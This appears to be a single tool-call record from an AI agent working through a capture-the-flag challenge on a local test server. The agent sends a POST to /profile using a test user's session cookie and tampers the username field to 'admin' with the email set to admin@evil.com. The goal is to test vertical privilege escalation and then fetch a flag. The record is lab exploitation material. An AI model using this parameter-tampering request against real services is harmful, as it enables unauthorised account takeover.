# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s, 2xx/302 为更新成功, 200 错误页为失败","directly_call_identifier":"post_profile_username_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3QifQ.atZtLg.yFv6rJUPl6Yk8KZnnlj4GenMy4w","https":"auto","method":"POST","post-params":"email=admin%40evil.com\u0026username=admin","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32888/profile"},"identifier":"email_update_bypass_test","next_movements":[{"content":"以 test 会话 POST /profile 并将 username 参数篡改为 admin，验证垂直越权","id":"post_profile_admin_tamper","op":"add"},{"content":"更新成功后 GET /profile 检索 flag","id":"profile_recheck_flag","op":"add"}],"server_name":"yak"}
```

